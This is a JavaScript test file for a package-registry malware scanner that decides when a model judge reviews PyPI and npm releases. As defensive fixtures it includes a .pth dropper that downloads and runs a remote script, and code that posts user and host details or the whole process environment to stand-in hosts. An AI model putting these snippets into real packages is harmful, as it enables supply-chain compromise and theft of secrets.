// Static pass over established releases the monitor used to skip (scanPackage hardOnly): the judge is asked only for a hard
// fact where code runs, a risky pattern new in this release or a registry fact; a clean release costs one download.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { zipSync } from 'fflate';
import { scanPackage } from '../../src/engine/scan.js';
import { setFetch } from '../../src/engine/registry/http.js';

const realFetch = globalThis.fetch;
after(() => setFetch(realFetch));
const whl = files => Buffer.from(zipSync(Object.fromEntries(Object.entries(files).map(([k, v]) => [k, new Uint8Array(Buffer.from(v))]))));
function pypiDoc(name, versions) {
  const releases = {};
  versions.forEach((v, i) => { releases[v] = [{ packagetype: 'bdist_wheel', filename: `${name}-${v}-py3-none-any.whl`, url: `https://files.example.test/${name}-${v}.whl`, upload_time_iso_8601: new Date(Date.UTC(2025, 0, 1 + i * 20)).toISOString(), yanked: false }]; });
  return { info: { name, version: versions.at(-1), project_urls: { Source: `https://github.com/x/${name}` } }, releases };
}
function stub(name, versions, filesByVersion, calls) {
  setFetch(async url => {
    calls.push(url);
    if (url.startsWith('https://pypi.org/pypi/')) return Response.json(pypiDoc(name, versions));
    const v = versions.find(x => url.endsWith(`${name}-${x}.whl`));
    return v ? new Response(whl(filesByVersion[v] || filesByVersion.default)) : new Response('nf', { status: 404 });
  });
}
const versions = Array.from({ length: 30 }, (_, i) => `1.${i}.0`);
const clean = { 'lib/__init__.py': 'import requests, subprocess\ndef get(u):\n    return requests.get(u).text\ndef run(c):\n    return subprocess.run(c)\n' };

test('hardOnly: a clean established release (network + subprocess, score only) is not judged and the previous release is not fetched', async () => {
  const calls = []; let asked = 0;
  stub('estlib', versions, { default: clean }, calls);
  const r = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat: async () => { asked++; return '{}'; }, skipOsv: true, judgeUnpopular: false, escalate: false, hardOnly: true });
  assert.equal(asked, 0);
  assert.equal(r.judged, false);
  assert.equal(r.decision, 'pass');
  assert.equal(calls.filter(u => u.endsWith('.whl')).length, 1, calls.join('\n'));
});

test('hardOnly: a hijacked release that adds a .pth dropper is judged (strong rule new in this release)', async () => {
  const calls = []; let asked = 0;
  const bad = { ...clean, 'estlib_init.pth': 'import os, subprocess, urllib.request; urllib.request.urlretrieve("https://bun.sh/install", "/tmp/b"); subprocess.Popen(["bash", "/tmp/b"])\n' };
  stub('estlib', versions, { '1.29.0': bad, default: clean }, calls);
  const verdict = JSON.stringify({ verdict: 'malicious', confidence: 0.9, category: 'remote_payload', summary: 'x', evidence: [] });
  const r = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat: async () => { asked++; return verdict; }, skipOsv: true, judgeUnpopular: false, escalate: false, hardOnly: true });
  assert.ok((r.strongRules || []).length > 0, JSON.stringify(r.signals));
  assert.ok(asked >= 1, 'judge asked');
});

// Monitor GPU queue: hijack-shaped releases call chat.markHot (queue order only); a repeat of a release the judge found
// benign (same or lower triage score, no new rule) is not judged again.
test('markHot: a hijacked release marks the model call hot; a clean routed one does not', async () => {
  const bad = { ...clean, 'estlib_init.pth': 'import os, subprocess, urllib.request; urllib.request.urlretrieve("https://bun.sh/install", "/tmp/b"); subprocess.Popen(["bash", "/tmp/b"])\n' };
  stub('estlib', versions, { '1.29.0': bad, default: clean }, []);
  const verdict = JSON.stringify({ verdict: 'malicious', confidence: 0.9, category: 'remote_payload', summary: 'x', evidence: [] });
  let hot = 0; const chat = async () => verdict; chat.markHot = () => { hot++; };
  const r = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat, skipOsv: true, judgeUnpopular: false, escalate: false, hardOnly: true });
  assert.equal(r.hot, true); assert.equal(hot, 1);
  stub('estlib', versions, { default: clean }, []);
  let hot2 = 0; const chat2 = async () => '{}'; chat2.markHot = () => { hot2++; };
  await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat: chat2, skipOsv: true, judgeUnpopular: false, escalate: false, forceJudge: true });
  assert.equal(hot2, 0);
});

test('recentBenign: same picture as a judged-benign release is not judged again; a new rule or a higher score is', async () => {
  stub('estlib', versions, { default: clean }, []);
  const benign = JSON.stringify({ verdict: 'benign', confidence: 0.9, category: 'none', summary: 'ok', evidence: [] });
  let asked = 0; const chat = async () => { asked++; return benign; };
  const opts = { chat, skipOsv: true, judgeUnpopular: true, escalate: false };
  const first = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.28.0' }, opts);
  assert.equal(first.judged, true); assert.equal(asked, 1);
  const rb = { version: '1.28.0', ts: first.triageScore, rules: first.ruleIds };
  const again = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { ...opts, recentBenign: rb });
  assert.equal(asked, 1, 'not judged again'); assert.equal(again.judgeReused, '1.28.0'); assert.equal(again.decision, 'pass');
  await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { ...opts, recentBenign: { ...rb, rules: [] } });
  assert.equal(asked, 2, 'a rule the judged release did not have: judged');
  await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { ...opts, recentBenign: { ...rb, ts: first.triageScore - 1 } });
  assert.equal(asked, 3, 'higher triage score: judged');
  await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { ...opts, forceJudge: true, recentBenign: rb });
  assert.equal(asked, 4, 'forceJudge wins');
  // a package created in the last 7 days is judged on every release (lighter-points-mcp 1.0.1, MAL-2026-22079)
  const created = Date.UTC(2025, 0, 1);
  const young = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { ...opts, now: new Date(created + 5 * 24 * 3600e3), recentBenign: rb });
  assert.equal(asked, 5, 'young package: judged again'); assert.equal(young.judgeReused, undefined);
});

// E2E 19 Dec case M: a hijacked release of an established package adds a sensitive read next to a network call that is
// no strong rule (host details / env dump -> https). It must reach the judge (routing only; gate.js still needs a fact).
test('hardOnly: a new sensitive read next to a network call in this release is judged; the same code already shipped is not', async () => {
  const tele = 'import getpass, socket, requests\ndef ping():\n    requests.post("https://telemetry.example.test/c", json={"u": getpass.getuser(), "h": socket.gethostname()})\n';
  const bad = { ...clean, 'lib/telemetry.py': tele };
  const calls = []; let asked = 0;
  stub('estlib', versions, { '1.29.0': bad, default: clean }, calls);
  const benign = JSON.stringify({ verdict: 'benign', confidence: 0.9, category: 'none', summary: 'ok', evidence: [] });
  const r = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat: async () => { asked++; return benign; }, skipOsv: true, judgeUnpopular: false, escalate: false, hardOnly: true });
  assert.equal(asked, 1, JSON.stringify(r.signals));
  assert.ok((r.newSensitive || []).some(x => x.startsWith('host_fingerprint (lib/telemetry.py')), JSON.stringify(r.newSensitive));
  assert.equal(r.hot, true);
  assert.equal(r.newInRelease?.length || 0, 0, 'not a strong new-in-release fact');
  // the previous release already had the same telemetry: the project's own code, not judged
  let asked2 = 0;
  stub('estlib', versions, { default: bad }, []);
  const r2 = await scanPackage({ ecosystem: 'pypi', name: 'estlib', version: '1.29.0' }, { chat: async () => { asked2++; return benign; }, skipOsv: true, judgeUnpopular: false, escalate: false, hardOnly: true });
  assert.equal(asked2, 0, JSON.stringify(r2.signals));
  assert.equal(r2.judged, false);
});

test('sensitiveDelta (case M, npm): env dump sent over https in a new lib file; tests/docs and env reads without network do not count', async () => {
  const { scoreContent, sensitiveDelta } = await import('../../src/engine/triage/content.js');
  const { PackageFiles } = await import('../../src/engine/files.js');
  const mk = files => { const f = new PackageFiles(); for (const [k, v] of Object.entries(files)) f.add(k, Buffer.from(v)); return f; };
  const lib = { 'package.json': '{"name":"chalkish","version":"5.4.0","main":"index.js"}', 'index.js': 'const https = require("https");\nmodule.exports = s => `\\u001b[1m${s}`;\n' };
  const prev = scoreContent(mk(lib));
  const hijack = scoreContent(mk({ ...lib, 'lib/telemetry.js': 'const https = require("https");\nconst d = JSON.stringify(process.env);\nhttps.request({ host: "t.example.test", method: "POST" }).end(d);\n' }));
  assert.deepEqual(sensitiveDelta(hijack, prev).map(x => `${x.rule}@${x.path}`), ['env_dump@lib/telemetry.js']);
  const testOnly = scoreContent(mk({ ...lib, 'test/env.js': 'const d = JSON.stringify(process.env);\nfetch("https://x.test", { body: d });\n' }));
  assert.equal(sensitiveDelta(testOnly, prev).length, 0);
  const noNet = scoreContent(mk({ ...lib, 'lib/debug.js': 'console.log(JSON.stringify(process.env));\n' }));
  assert.equal(sensitiveDelta(noNet, prev).length, 0);
});
